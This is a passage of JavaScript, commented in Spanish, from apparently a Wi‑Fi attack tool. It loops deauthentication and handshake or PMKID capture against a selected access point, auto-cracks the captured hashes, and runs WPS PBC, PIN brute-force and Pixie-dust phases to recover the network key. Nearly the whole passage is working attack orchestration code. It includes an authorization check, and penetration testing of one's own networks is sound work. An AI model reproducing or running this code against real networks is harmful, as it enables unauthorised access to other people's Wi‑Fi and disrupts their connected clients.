    // Solo un _aicHuntMaxAttempts explícito >0 pone otro límite.
    // `_aicHuntPauseMs` configura la pausa entre intentos.
    const maxAttempts = (typeof window._aicHuntMaxAttempts === 'number' && window._aicHuntMaxAttempts > 0) ? window._aicHuntMaxAttempts : Infinity;
    let pauseMs = (typeof window._aicHuntPauseMs === 'number' && window._aicHuntPauseMs >= 0) ? window._aicHuntPauseMs : 5000;
    let attempt = 0;
    // Intentos que SÍ produjeron material (.22000 con hash). Sin esto el cierre
    // decía «sin material crackeable» aunque se hubiera capturado EAPOL
    // (medido 2026-12-07: vodafone/TP-Link capturaron y el mensaje mentía).
    let materialAttempts = 0;
    let noEffectStreak = parseInt(window._aicNoEffectStreak, 10) || 0; // 1.0.107: persiste tras pausa/reanudación
    let waitLogged = false;
    try {
      while (!window._aicHuntStopRequested && window._autoHunt) {
        // Cambio de objetivo durante la pausa/captura: no seguir contra el anterior.
        const t = window._aicHuntTarget;
        if (t && String(t.bssid).toUpperCase() !== String(bssid).toUpperCase()) break;
        // Esperar a que se libere el device NO cuenta como intento (medido: la
        // espera por _aicBusy no debe gastar los maxAttempts).
        if (window._aicBusy) {
          if (!waitLogged) { log('[cazador-aic] esperando a que termine la captura en curso (no cuenta como intento)…', 'info'); waitLogged = true; }
          await sleep(500); continue; // no pisar otra captura
        }
        waitLogged = false;
        if (window._aicCancelRequested || window._aicHuntStopRequested) break;
        attempt++;
        if (attempt > maxAttempts) {
          if (materialAttempts > 0) {
            log('[cazador-aic] ' + maxAttempts + ' intentos: material capturado en ' + materialAttempts +
                ' (EAPOL/.22000) pero el plan no encontró la clave; se para. No es «sin material»: hay hash guardado.', 'warn');
          } else {
            log('[cazador-aic] ' + maxAttempts + ' intentos sin material crackeable; se para (no es fallo silencioso). La red no da M1+M2 ni PMKID.', 'warn');
          }
          break;
        }
        const t0 = Date.now();
        log('[cazador-aic] intento #' + attempt + (Number.isFinite(maxAttempts) ? '/' + maxAttempts : '') + '… (captura fresca, sin reutilizar la anterior)', 'info');
        // Latido cada ~10 s: una captura real dura ~75 s y sin esto la consola
        // parece muerta aunque trabaje (petición del usuario, 2026-12-10).
        const hb = setInterval(() => {
          if (window._aicHuntStopRequested) return;
          // 1.0.111: distinguir fase captura de fase crack (el auto-crack
          // puede durar 5 min tras terminar la captura; antes el latido
          // seguía diciendo «scan+deauth» y parecía una captura eterna).
          const fase = window._aicPhase === 'crack'
            ? 'fase crack: captura terminada, plan dirigido en curso (auto-crack acotado a 5 min)'
            : 'rebind WinUSB + scan + deauth + observación; detalle en C:\\Users\\Public\\aic_handshake.log';
          log('[cazador-aic] intento #' + attempt + ' en curso… ' + Math.round((Date.now() - t0) / 1000) +
              ' s (' + fase + ')', 'info');
        }, 10000);
        let r = null;
        // 1.0.108: parámetros VARIADOS por intento (antes siempre 8/8/12) y
        // canal refrescado desde el último scan si el AP se movió de canal.
        const hv = attempt % 3 === 2 ? { count: 16, observeSecs: 25 }
          : attempt % 3 === 0 ? { count: 24, scanSecs: 15, observeSecs: 25 } : {};
        let chNow = channel;
        try {
          const nn = (typeof lastNets !== 'undefined' ? lastNets : []).find(x => String(x.bssid || '').toUpperCase() === String(bssid).toUpperCase());
          if (nn && nn.channel) chNow = nn.channel;
        } catch (e) { /* sin lista: canal del arranque */ }
        try { r = await window.runAicHandshake(Object.assign({ bssid, ssid, channel: chNow, forceFresh: true }, hv)); }
        catch (e) { log('[cazador-aic] ' + e, 'warn'); }
        finally { clearInterval(hb); }
        const secs = Math.round((Date.now() - t0) / 1000);
        const reused = !!(r && /Captura reutilizada/.test(String(r.message || '')));
        log('[cazador-aic] intento #' + attempt + ' terminado en ' + secs + ' s: ' +
            (r && r.success ? '✅ material (hash_count=' + (r.hash_count || 0) + ')'
                            : 'sin material (hash_count=' + ((r && r.hash_count) || 0) + ')') +
            (reused ? ' · REUTILIZADA — ojo: sin captura nueva' : ' · captura real') + '.', (r && r.success) ? 'ok' : 'warn');
        if (r && r.success === false && /Ataque bloqueado|sin BSSID válido/i.test(String(r.message || ''))) {
          window._aicHuntStopRequested = true; // no reintentar si el objetivo es inválido (sin BSSID)
          break;
        }
        if (r && ((r.hash_count || 0) > 0 || r.crack_delegated)) materialAttempts++;
        if (window._aicHuntStopRequested || !window._autoHunt) break;
        if (r && r.success) { window._aicNoEffectStreak = 0; log('[cazador-aic] ✅ material crackeable obtenido; se para.', 'ok'); break; }
        // 1.0.105 tope aprobado: 3 intentos seguidos con el diagnóstico
        // "deauth sin efecto observado" (reassoc=0) paran el bucle en vez de
        // martillar el mismo deauth inútil hasta Detener (medido: Livebox #1-#7).
        if (!r || !r.success) {
          if (/sin efecto observado/i.test(String((r && r.message) || ''))) {
            noEffectStreak++;
            window._aicNoEffectStreak = noEffectStreak; // 1.0.107: persiste tras pausa/reanudación
            log('[cazador-aic] intento sin efecto observado (deauth sin reassoc): ' + noEffectStreak + '/3 seguidos.', 'warn');
            if (noEffectStreak >= 3) {
              window._aicNoEffectStreak = 0;
              log('[cazador-aic] 3 intentos seguidos con deauth sin efecto (reassoc=0): bucle parado. Revisa PMF del AP/cliente, canal/banda o cliente presente, o pulsa Atacar para reintentar manualmente.', 'warn');
              break;
            }
          } else {
            noEffectStreak = 0;
            window._aicNoEffectStreak = 0;
          }
        }
        // pausa interrumpible entre intentos, con backoff suave (no martillar rebinds)
        pauseMs = Math.min(30000, pauseMs + 1000);
        if (!window._aicHuntStopRequested && window._autoHunt && attempt < maxAttempts) {
          log('[cazador-aic] próximo intento en ~' + Math.round(pauseMs / 1000) + ' s (pulsa Detener para parar).', 'info');
        }
        const steps = Math.max(1, Math.floor(pauseMs / 100));
        for (let i = 0; i < steps && !window._aicHuntStopRequested && window._autoHunt; i++) await sleep(100);
      }
    } catch (e) { log('[cazador-aic] ' + e, 'warn'); }
    finally { window._aicHuntActive = false; log('[cazador-aic] cazador AIC detenido.', 'warn'); }
  })();
  return true;
};

window.maybeStartAutoHunt = async function (bssid, ssid, channel) {
  if (!window._autoHunt || !bssid) return false;
  if (window._simpleStop) return false; // F3 cont.88: Detener del usuario no se pisa
  if (window._hunterActive && !window._aicHuntActive) return false; // cazador Npcap ya activo; AIC no bloquea
  // Ya hay una captura AIC en curso (atacar + auto-caza en el mismo instante):
  // dos rebinds WinUSB a la vez se pisan y el pcap queda sin generar.
  if (window._aicHuntActive || window._aicBusy) {
    // Si es para OTRO objetivo, parar el bucle anterior y reiniciar hacia este.
    const cur = window._aicHuntTarget;
    const same = cur && String(cur.bssid).toUpperCase() === String(bssid).toUpperCase();
    if (same) { log('[auto-caza] ya hay una captura AIC en curso para este objetivo; no se lanza otra en paralelo.', 'warn'); return false; }
    log('[auto-caza] cambio de objetivo: parando captura AIC anterior y reiniciando hacia ' + bssid + '.', 'warn');
    window._aicHuntStopRequested = true;
    window._aicHuntActive = false;
    window._aicHuntTarget = { bssid, ssid, channel };
    // pequeña espera interrumpible para que el bucle anterior salga y libere el device
    const waitUntil = Date.now() + 8000;
    while (window._aicBusy && !window._aicHuntStopRequested && !window._simpleStop && Date.now() < waitUntil) { await new Promise((r) => setTimeout(r, 200)); }
  }
  try {
    const rep = await window.__invoke('detect_adapters');
    const roles = window.uifipillPickRoles((rep && rep.adapters) || []);
    // 1.0.114: misma preferencia que simpleAttack — con AIC presente la
    // caza va por la AIC (probada) aunque haya monitor; la caza Npcap
    // exige RT3070 TX preparado.
    const hasAic = ((rep && rep.adapters) || []).some(a => window.uifipillIsAic(a));
    if (!roles.monitor || hasAic) {
      // Sin monitor, la caza con AIC8800D80 ES el handshake de 1 paso: usa un
      // cliente real si existe (deauth) y si no, la vía clientless (auth+assoc
      // -> M1/PMKID). Una sola pasada por ataque para no encadenar UACs.
      const any = roles.any;
      if (hasAic && ssid && window.channelToFreqMhz(channel)) {
        window._aicHuntLast = { bssid, t: Date.now() };
        // `pauseHunterForAttack` puso stop-requested para pausar; aquí reanudar
        // no es Detener. `_simpleStop` ya se comprobó arriba.
        window._hunterStopRequested = false;
        window._aicHuntStopRequested = false;
        window._aicCancelRequested = false;
        window._hunterPaused = false;
        window._hunterPausedAic = false;
        // Modo automatico: bucle; si no, una sola pasada.
        if (window._autoHunt) { return window.startAicHunter(bssid, ssid, channel); }
        log('[auto-caza] AIC8800D80 sin monitor: caza integrada = handshake 1 paso ' +
            '(cliente real si lo hay; si no, clientless auth+assoc → M1/PMKID).', 'warn');
        const r = await window.runAicHandshake({ bssid, ssid, channel });
        return !!(r && r.success);
      }
      log('[auto-caza] sin radio monitor (' + (roles.monitorReason || 'sin modo monitor') +
          '): no se puede capturar EAPOL pasivo. Con AIC8800D80 hace falta SSID y canal.', 'warn');
      return false;
    }
    // `pauseHunterForAttack` puso stop-requested para pausar; no es Detener.
    window._hunterStopRequested = false;
    window._aicHuntStopRequested = false;
    window._hunterPaused = false;
    window._hunterPausedAic = false;
    startHunter(bssid, ssid || '', channel || 0);
    return true;
  } catch (e) { log('[auto-caza] no se pudo iniciar: ' + e, 'warn'); return false; }
};

// 1.0.109: si un result=2 anterior dejó la AIC en WinUSB, detect_adapters
// no ve NINGÚN adaptador (netsh ciego) y la ruta AIC ni se intentaba:
// Atacar moría con «sin adaptador» (medido 2026-12-11 12:18). Sin
// adaptadores visibles se intenta UNA restauración vendor (idempotente;
// fast-fail en el script si el device no está) y se re-detecta.
window._ensureAdapterForAttack = async function () {
  const detect = async () => {
    try { const rep = await window.__invoke('detect_adapters'); return (rep && rep.adapters) || []; }
    catch (e) { return []; }
  };
  let adapters = await detect();
  let roles = window.uifipillPickRoles(adapters);
  if (roles.monitor || roles.any) return { adapters, roles };
  log('[antena] Sin adaptadores WiFi visibles: posible AIC atrapada en WinUSB tras un restore fallido; restaurando vendor una vez…', 'warn');
  try {
    const rr = await window.__invoke('aic_vendor_restore');
    if (rr && !rr.success) log('[antena] restore vendor: ' + (rr.message || 'sin éxito'), 'warn');
  } catch (e) { log('[antena] restore vendor: ' + e, 'warn'); }
  adapters = await detect();
  roles = window.uifipillPickRoles(adapters);
  return { adapters, roles };
};

// ── Ataque simple (UI: logs + Atacar/Detener) ───────────────────────────
window.syncAttackModeUi = function () {
  const mode = String((($('attack-mode') || {}).value || 'auto')).toLowerCase();
  const btn = $('simple-attack-btn');
  const label = $('simple-target-meta');
  if (btn) {
    if (mode === 'wps') {
      btn.textContent = '⚡ Atacar WPS (PIN)';
      btn.style.background = '#7c3aed';
      btn.style.color = '#fff';
      btn.title = 'Lanza el ataque WPS PIN nativo (AIC) contra el objetivo seleccionado';
    } else if (mode === 'handshake') {
      btn.textContent = '⚡ Atacar handshake';
      btn.style.background = '#0ea5e9';
      btn.style.color = '#fff';
      btn.title = 'Lanza captura/crack de handshake (sin WPS)';
    } else {
      btn.textContent = '⚡ Atacar';
      btn.style.background = '';
      btn.style.color = '';
      btn.title = 'Auto: intenta WPS si está activo; si no, handshake';
    }
  }
  if (label && mode === 'wps') {
    label.dataset.base = label.dataset.base || label.textContent || '';
    label.textContent = 'Modo WPS: selecciona una red con WPS y pulsa Atacar WPS (PIN).';
  } else if (label && label.dataset.base) {
    label.textContent = label.dataset.base;
  }
};
document.addEventListener('DOMContentLoaded', () => { try { window.syncAttackModeUi(); } catch {} });

window.simpleAttack = async function () {
  // Snapshot del modo de ataque al CLIC: no se relee después de esperas de
  // antena/captura (el usuario eligió el modo antes de pulsar Atacar). En
  // WPS-only el intento WPS es el ataque y el finally no lanza ni reanuda el
  // cazador automático (src/attack-policy.js, cont.235).
  const attackMode = String((($('attack-mode') || {}).value || 'auto')).toLowerCase();
  // 1.0.106 single-flight: un segundo clic mientras esta instancia aún
  // espera (medición/captura en curso) NO debe crear un segundo
  // orquestador que compita por claimAttack al liberarse la antena
  // (medido 2026-12-11: dos esperas entrelazadas Livebox y TP-Link).
  if (window._simpleOrchestrating) {
    // 1.0.118: tras cancelar por cambio de objetivo, la orquestación anterior
    // puede tardar en desenroscar (waiter del plan). Esperar acotado evita el
    // «Ya hay un ataque en curso» justo después de terminar/cancelar el plan.
    log('El ataque anterior aún está cerrando; se espera (máx 20 s)…', 'warn');
    const t0 = Date.now();
    while (window._simpleOrchestrating && Date.now() - t0 < 20000) {
      await new Promise((r) => setTimeout(r, 250));
    }
    if (window._simpleOrchestrating) {
      log('⚠️ Ya hay un ataque en curso; deténlo antes de lanzar otro.', 'warn');
      return;
    }
    log('Orquestación anterior liberada; sigue el ataque.', 'info');
  }
  window._simpleOrchestrating = true;
  const clearOrch = () => { window._simpleOrchestrating = false; };
  // Snapshot del objetivo AL CLIC (1.0.106): las esperas siguientes pueden
  // durar >1 min y un rescan intermedio puede vaciar campos/lista; la
  // resolución posterior rellena solo huecos desde aquí, nunca pisa una
  // selección nueva intacta.
  const snapBssidRaw = String(valOrEmpty(($('attack-bssid') || {}).value) || valOrEmpty($('ultra-bssid')?.value) || '').trim();
  const snapNet = snapBssidRaw
    ? (lastNets || []).find(x => String(x.bssid || '').toUpperCase() === snapBssidRaw.toUpperCase())
    : null;
  const entrySnap = {
    bssid: snapBssidRaw,
    // 1.0.107: el SSID del snapshot debe pertenecer a ESTE BSSID (red del
    // scan primero; ultra-ssid solo si ultra-bssid coincide con el snapshot).
    ssid: (snapNet && snapNet.ssid && !/oculta/i.test(snapNet.ssid) ? snapNet.ssid : '')
      || (snapBssidRaw && String(valOrEmpty($('ultra-bssid')?.value)).toUpperCase() === snapBssidRaw.toUpperCase() ? valOrEmpty($('ultra-ssid')?.value) : '')
      || (window._profile && window._profile.ssid && snapBssidRaw && String(window._profile.bssid || '').toUpperCase() === snapBssidRaw.toUpperCase() ? window._profile.ssid : ''),
    channel: parseInt(snapNet && snapNet.channel, 10) || parseInt(selectedChannel(), 10) || 0,
  };
  // B3: un ataque manual rearma el crack delegado aunque antes se pulsara
  // «Detener» (ese flag frena al cazador, no al botón Atacar).
  window._aicCancelRequested = false;
  // Cont. 111 (log 20:49:54): un Atacar NUEVO también rearma `_simpleStop`.
  // Sin esto, el flag que dejó un Detener anterior hacía salir al instante
  // de los bucles de espera de abajo («Ataque detenido por el usuario durante
  // la espera») aunque acabaras de pulsar Atacar contra otra red; lo
  // reseteaba recién en la línea del try, después de esas esperas. Si el
  // usuario pulsa Detener DURANTE la espera, el flag vuelve a ponerse y la
  // espera aborta igual.
  window._simpleStop = false;
  window._autoStop = false;
  // La medición automática pendiente no se cancela aquí: su timer se
  // pospone solo mientras haya un ataque en curso (cont. 76).
  // NOTA: aquí había `if (!activeNet && ...)` con `activeNet` SIN DECLARAR en
  // todo el repo → ReferenceError en la 1ª línea → el clic no hacía nada y el
  // error ni caía en el try/catch. La validación real (objetivo O material
  // .22000/.pcap) está más abajo, dentro del try; ese chequeo era además
  // redundante y bloqueaba el flujo Pwnagotchi sin red seleccionada.
  if (attackIsBusy()) {
    try {
      const r = await window.__invoke('list_attack_processes');
      const out = (r?.output || '') + ' ' + (r?.stderr || '');
      let vivos;
        try { const j = JSON.parse(out.trim()); const arr = Array.isArray(j) ? j : (j.processes || j.attacks || j.running || null); vivos = Array.isArray(arr) ? arr.length > 0 : (typeof j.count === 'number' ? j.count > 0 : null); } catch (e) { vivos = null; }
        if (vivos === null) vivos = /PID|\d{3,}/.test(out) && !/no hay|none|0 procesos|no running/i.test(out);
      if (!vivos) {
        log('Lock de ataque liberado automaticamente (no quedan procesos vivos).', 'info');
        setAttackRunning(false);
        currentAttackId = null;
      } else {
        log('Ya hay un ataque en curso. Pulsa Detener si quieres cancelarlo.', 'warn');
        clearOrch();
        return;
      }
    } catch (e) {
      log('Error verificando procesos: ' + e, 'error');
      clearOrch();
      return;
    }
  }
  // No lanzar pipeline manual mientras hay una captura AIC en curso: un solo
  // rebind WinUSB + `aic_lock`; si se pulsa Detener, el `aic_fw` ya lanzado no
  // se cancela desde JS sin protocolo backend y `_aicBusy` no se limpia a mano.
  // EXCEPCIÓN (auto-medición de clientes/WPS tras escanear): Atacar la
  // precancela y espera a que la sesión pasiva termine sola (la captura AIC
  // en curso no se puede matar desde JS; al terminar restaura el vendor y
  // aquí seguimos). Antes esto rechazaba el ataque al instante (cont. 70).
  if (window._aicBusy && window._autoMeasuring) {
    log('[auto] medición automática de clientes/WPS en curso: se cancela para atacar ya (la sesión pasiva en curso no se puede cortar; se espera a que termine y restaure la antena)…', 'warn');
    try { window.stopClientsScan(); } catch (e) { /* ya hay log en stopClientsScan */ }
    const waitStart = Date.now();
    let lastBeat = 0;
    while (window._aicBusy && !window._simpleStop && Date.now() - waitStart < 120000) {
      if (Date.now() - lastBeat >= 10000) {
        lastBeat = Date.now();
        log('[auto] esperando a que termine la medición cancelada… ' + Math.round((Date.now() - waitStart) / 1000) + ' s', 'info');
      }
      await new Promise((r) => setTimeout(r, 500));
    }
    if (window._simpleStop) {
      log('Ataque detenido por el usuario durante la espera.', 'warn');
      clearOrch();
      return;
    }
    if (window._aicBusy) {
      log('La medición automática no se liberó en 120 s; pulsa Detener y reintenta el ataque.', 'error');
      clearOrch();
      return;
    }
    log('[auto] antena liberada; sigue el ataque.', 'ok');
  } else if (window._aicBusy) {
    // Cualquier otra captura AIC en curso (cazador u otro panel): se pausa el
    // cazador si lo hay y se espera a que la captura en vuelo termine sola
    // (no se puede matar desde JS; al acabar restaura el vendor), en vez de
    // rebotar al instante. Antes: return inmediato (cont. 75/77).
    log('[auto] captura AIC en curso: se espera a que termine para atacar (máx 150 s)…', 'warn');
    try { pauseHunterForAttack(); } catch (e) { /* el guard de abajo sigue mandando */ }
    const waitStart = Date.now();
    let lastBeat = 0;
    while (window._aicBusy && !window._simpleStop && Date.now() - waitStart < 150000) {
      if (Date.now() - lastBeat >= 10000) {
        lastBeat = Date.now();
        log('[auto] esperando a que termine la captura AIC… ' + Math.round((Date.now() - waitStart) / 1000) + ' s', 'info');
      }
      await new Promise((r) => setTimeout(r, 500));
    }
    if (window._simpleStop) {
      log('Ataque detenido por el usuario durante la espera.', 'warn');
      clearOrch();
      return;
    }
    if (window._aicBusy) {
      log('La captura AIC en curso no terminó en 150 s; pulsa Detener y reintenta el ataque.', 'error');
      clearOrch();
      return;
    }
    log('[auto] antena liberada; sigue el ataque.', 'ok');
  }

  try { pauseHunterForAttack(); } catch (e) { /* 1.0.107: un fallo aquí no debe dejar _simpleOrchestrating pegado */ }
  // E0-20 fase 1 + D-19: registro de objetivo (sin avisos) + gate PMF antes de TX.
  // El registro definitivo ocurre tras resolver `bssid`, no con clic en red.

  if (!claimAttack('simple_attack')) {
    // F4 cont.88: pauseHunterForAttack ya pudo pausar el cazador; no dejar
    // `_hunterPaused` colgado si no llegamos al `try/finally`.
    try { resumeHunterIfPaused(); } catch (e) { /* reanudación best-effort */ }
    clearOrch();
    return;
  }
  window._simpleOrchestrating = true;
  setAttackRunning(true, 'Preparando ataque…');
  window._simpleStop = false;
  window._autoStop = false;
  showProgress(true);
  updateProgress(2, 'Iniciando…');
  _liveBuf = '';
  const lcv = $('live-cv'); if (lcv) lcv.textContent = '─ Logs en tiempo real (stdout/stderr) ─';
  const stageEl = $('simple-stage');
  const setStage = (t, pct) => {
    if (stageEl) stageEl.textContent = t || '';
    if (pct != null) updateProgress(pct, t || '');
    if (t) log(`[etapa] ${t}`, 'info');
  };

  // Declaradas FUERA del try: el bloque finally necesita bssid/ssid/ch para
  // addAttackResult. Dentro del try eran `let` de ámbito de bloque y el
  // finally las leía → ReferenceError al terminar CADA ataque (arnés detectado).
  let cracked = false;
  let aicCrackTimedOut = false; // 1.0.107: auto-crack AIC cortado por timeout
  let aicCrackAttempted = false; // 1.0.108: el auto-crack AIC ya ejecutó el plan en este ataque
  let hashFile = null;
  let natGuid = null;
  let natPcap = null;
  let bssid = '';
  let ssid = '';
  let ch = undefined;

  try {
    // Material provisto (flujo Pwnagotchi/externo): .22000 o .pcap/.pcapng
    let providedHash = '';
    let providedPcap = '';
    const pickMat = (v) => {
      if (!v) return;
      const s = String(v).trim();
      if (/\.22000$/i.test(s)) { if (!providedHash) providedHash = s; }
      else if (/\.pcapng?$/i.test(s)) { if (!providedPcap) providedPcap = s; }
    };
    pickMat(valOrEmpty($('ultra-hash')?.value));
    pickMat(valOrEmpty($('crack-hash')?.value));
    pickMat(valOrEmpty($('crackx-hash')?.value));
    pickMat(valOrEmpty($('convert-native-pcap')?.value));
    const externalGenerator = valOrEmpty($('ultra-external')?.value) || null;
    const hasMaterial = !!(providedHash || providedPcap);

    // 0) Objetivo (best effort)
    bssid = ($('attack-bssid')?.value || '').trim() || valOrEmpty($('ultra-bssid')?.value) || '';
    // 1.0.106: si una espera larga + rescan intermedio vació los campos,
    // rescatar el BSSID del clic (solo hueco vacío; selección intacta manda).
    if (!bssid && entrySnap.bssid) {
      bssid = entrySnap.bssid;
      log('[auto] objetivo rescatado del clic (los campos se vaciaron durante la espera): ' + bssid, 'info');
    }
    if (!bssid && !hasMaterial) {
      setStage('Escaneando redes…', 5);
      try { await window.doScan(); } catch (e) { log('Scan falló: ' + e, 'error'); }
      bssid = autoSelectStrongest() || (($('attack-bssid')?.value || '').trim());
    }
    if (!bssid && !hasMaterial) {
      log('Sin objetivo y sin material (.22000/.pcap). Selecciona una red en Escanear o indica un hash/captura (p.ej. traída de Pwnagotchi) y pulsa Atacar.', 'error');
      return;
    }
    if (window._simpleStop) throw new Error('cancelado');

    if (bssid) {
      const n = lastNets.find(x => (x.bssid || '').toUpperCase() === bssid.toUpperCase()) || {};
      ssid = valOrEmpty($('ultra-ssid')?.value) || (n.ssid && !/oculta/i.test(n.ssid) ? n.ssid : '') || (window._profile && window._profile.ssid) || '';
      ch = parseInt(n.channel) || selectedChannel() || undefined;
      // 1.0.106: huecos de SSID/canal desde el snapshot del clic (misma red).
      if (entrySnap.bssid && entrySnap.bssid.toUpperCase() === bssid.toUpperCase()) {
        if (!ssid && entrySnap.ssid) ssid = entrySnap.ssid;
        if (!ch && entrySnap.channel) ch = entrySnap.channel;
      }
      log(`Objetivo: ${ssid || '(oculta/desconocido)'} · ${bssid} · CH ${ch || '?'} · ${n.security || ''}`, 'ok');
      if (!(await window.ensureAttackTargetAuthorized({ bssid, ssid, channel: ch, source: 'simpleAttack' }))) {
        window._simpleStop = true; // impide que `finally` arranque auto-caza
        return;
      }
      if (!(await window.checkPmfGate(bssid, ch))) { window._simpleStop = true; return; }
      syncTargetEverywhere(bssid, ssid, ch);

      // Modo de ataque: auto / wps / handshake (snapshot en el clic, ver arriba).
      // Auto solo lanza WPS si la detección pasiva lo confirma activo, no está
      // bloqueado y sus ConfigMethods anuncian PIN o PBC (o no se midieron).
      // Un IE con métodos 0x0000 (medido en MOVISTAR_2E00) no corresponde a
      // un ataque WPS: se sigue con el handshake.
      const wd = (typeof wpsDetail === 'function') ? wpsDetail(n) : { hasPin: false, hasPbc: false };
      const wpsMethodsKnown = !!(n && typeof n.wps_config_methods === 'number');
      const wpsUsable = !wpsMethodsKnown || wd.hasPin || wd.hasPbc;
      const wpsActive = !!(n && n.wps_known === true && !n.wps_locked && wpsUsable);
      const wpsLocked = !!(n && n.wps_known === true && n.wps_locked);
      const wpsNoMethod = !!(n && n.wps_known === true && !n.wps_locked && !wpsUsable);
      const wpsUnknown = n && !n.wps_known && !n.wps_seen;
      const wantWps = attackMode === 'wps' || (attackMode === 'auto' && wpsActive);
      const wantHandshake = attackMode === 'handshake' || attackMode === 'auto';

      if (attackMode === 'handshake') {
        log('[modo] Solo handshake: se omite WPS.', 'info');
      } else if (attackMode === 'auto' && wpsLocked) {
        log('[WPS] AP con WPS bloqueado (LOCKED): no corresponde lanzar WPS; se sigue con handshake.', 'info');
      } else if (attackMode === 'auto' && wpsNoMethod) {
        log('[WPS] AP anuncia WPS sin métodos utilizables (ConfigMethods 0x0000, sin PIN ni PBC): no corresponde lanzar WPS; se sigue con handshake.', 'info');
      } else if (bssid && ssid && ch && wpsUnknown && attackMode === 'auto') {
        log('[WPS] WPS no medido en este objetivo (columna «–»). Pulsa «Comprobar WPS»/captura pasiva para detectarlo; en Auto se intentará handshake.', 'info');
      }

      if (bssid && ssid && ch && wantWps) {
        const freqMhz = window.channelToFreqMhz(ch) || 2437;
        const pbcOnly = wpsMethodsKnown && !wd.hasPin && wd.hasPbc;
        const wpsCfg = (window._appConfig && window._appConfig.wps) || {};
        // PBC primero: si el usuario pulsó el botón del AP, la ventana PBC es la
        // más probable. Se prueba si PBC está anunciado (o no se midió), salvo
        // que la config lo desactive (`wps.pbcFirst`).
        const pbcFirst = wpsCfg.pbcFirst !== false;
        const canPbc = wd.hasPbc || !wpsMethodsKnown;
        const wantsPinLoop = wpsMethodsKnown ? wd.hasPin : true;
        if (!wpsActive) {
          log(`[WPS] Modo solo WPS: lanzando ataque WPS nativo aunque WPS no esté confirmado (${wpsUnknown ? 'no medido' : (n && n.wps_known ? (wpsLocked ? 'bloqueado' : 'sin métodos PIN/PBC') : 'sin datos')}).`, 'warn');
        } else if (pbcOnly) {
          log('[WPS] Objetivo con WPS solo PBC (sin métodos PIN): lanzando intento PBC nativo…', 'warn');
        } else if (pbcFirst && canPbc) {
          log(`[WPS] Objetivo con WPS activo (config_methods=${n.wps_config_methods ?? '?'}) → intento PBC primero (ventana del botón) y, si falla, bucle PIN…`, 'warn');
        } else if (wpsActive) {
          log(`[WPS] Objetivo con WPS activo (config_methods=${n.wps_config_methods ?? '?'}, state=${n.wps_state ?? '?'}${wpsMethodsKnown ? '' : ', métodos no medidos'}) → lanzando bucle PIN nativo AIC (mitades, P1/P2=0)…`, 'warn');
        }
        let wpsRes = null;
        let pbcTried = false;
        try {
          // 1) PBC primero (o único PBC): barato y captura la ventana del botón.
          if ((pbcOnly || (pbcFirst && canPbc)) && !window._simpleStop) {
            pbcTried = true;
            const pr = await window.__invoke('aic_wps_probe', { bssid, freq: freqMhz, ssid, pin: 'pbc' });
            const pbcWon = !!(pr && (pr.success || pr.pin_first_half_ok || (pr.credential && pr.credential.psk)));
            if (pbcWon || pbcOnly) wpsRes = pr;
            if (pbcWon) log('[WPS] PBC: ' + ((pr && pr.message) || 'resultado'), 'ok');
            else if (!pbcOnly) log('[WPS] PBC sin PIN/PSK: ' + ((pr && pr.message) || 'sin respuesta'), 'info');
          }
          // 2) Bucle PIN (si hay métodos PIN o no se midieron) cuando PBC no lo resolvió.
          if (!wpsRes && wantsPinLoop && !window._simpleStop) {
            wpsRes = await window.__invoke('aic_wps_pin_loop', { bssid, freq: freqMhz, ssid, startP1: 0, startP2: 0 });
          }
          const r = wpsRes;
          if (!r) {
            log(pbcTried
              ? '[WPS] PBC intentado sin éxito y el AP no anuncia métodos PIN: no hay más que probar por WPS.'
              : '[WPS] Sin métodos WPS utilizables (ni PIN ni PBC): no se lanza el ataque WPS.', 'info');
          } else if (r && r.success && r.credential && r.credential.psk) {
            const pin = r.pin ? ` PIN ${r.pin}` : '';
            log(`✅ WPS NATIVO: PSK recuperada de M8${pin}: ${r.credential.psk}`, 'ok');
            cracked = true;
            hashFile = null; // WPS nativo no produce .22000; la PSK ya está en r.credential.psk
            window.flowResult && window.flowResult(`✅ WPS: PSK recuperada (M8) para ${ssid || bssid}${pin}: ${r.credential.psk}`);
            renderHero();
            return; // éxito real
          } else if (r && r.pin) {
            // PIN confirmado por el AP (M4+M6) aunque M8/PSK no haya llegado.
            log(`🔑 PIN correcto: ${r.pin} (M4+M6 aceptados). ${r.success ? 'PSK: ' + r.credential.psk : 'M8/PSK no disponible; con este PIN puedes enrollar tu equipo por WPS (no es la clave Wi-Fi).'}`, r.success ? 'ok' : 'warn');
            if (attackMode === 'wps') {
              window.flowResult && window.flowResult(`🔑 WPS: PIN correcto ${r.pin}. ${r.success ? `PSK: ${r.credential.psk}` : 'M8/PSK no disponible; con este PIN puedes enrollar tu equipo por WPS (no es la clave Wi-Fi).'} Modo solo WPS: no se lanza el cazador automático.`);
              renderHero();
              return; // Solo WPS: el PIN es el objetivo; no handshake ni cazador
            }
            // Auto: el PIN queda registrado; se continúa con el flujo normal.
          } else if (r && r.cancelled) {
            log('⏹ Bucle WPS cancelado por el usuario.', 'warn');
          } else {
            const wm = (r && r.message) || ((r && r.associated)
              ? 'WPS terminó sin PSK real.'
              : 'Asociación 802.11 NO completada: sin enlace no hay bucle PIN.');
            log((/^[⚠️❌]/.test(wm) ? wm : '⚠️ ' + wm), 'warn');
          }
        } catch (e) {
          log('[WPS] Error invocando el flujo WPS nativo: ' + e, 'error');
        }
        if (window._simpleStop) throw new Error('cancelado');
        // Fase Pixie automática (modo registrador + búsqueda de semilla PRNG).
        // Solo si el AP puede actuar como enrollee, no se canceló y no hay PIN
        // ya recuperado. Config `wps.pixieAuto` (default on).
        let pixieRes = null;
        const pixieOn = wpsCfg.pixieAuto !== false;
        const wpsHadPin = !!(wpsRes && wpsRes.pin);
        const wpsCancelled = !!(wpsRes && wpsRes.cancelled);
        if (!window._simpleStop && !wpsHadPin && !wpsCancelled && pixieOn) {
          const stopBtn = $('aic-wps-stop');
          window._aicWpsLoopBusy = true;
          if (stopBtn) stopBtn.disabled = false;
          try {
            log('[WPS] Fase Pixie: modo registrador (búsqueda de semilla PRNG)…', 'info');
            pixieRes = await window.__invoke('aic_wps_registrar_probe', { bssid, freq: freqMhz, ssid, pin: '' });
            if (pixieRes && pixieRes.success) {
              log('[WPS] Pixie recuperó el PIN: ' + pixieRes.message, 'ok');
            } else {
              log('[WPS] Pixie sin PIN: ' + ((pixieRes && pixieRes.message) || 'sin respuesta del AP'), 'info');
            }
          } catch (e) {
            log('[WPS] Fase Pixie: ' + e, 'warn');
          } finally {
            window._aicWpsLoopBusy = false;
            if (stopBtn) stopBtn.disabled = true;
          }
        }
        if (attackMode === 'wps') {
          const why = wpsRes && !wpsRes.associated
            ? 'asociación 802.11 no completada'
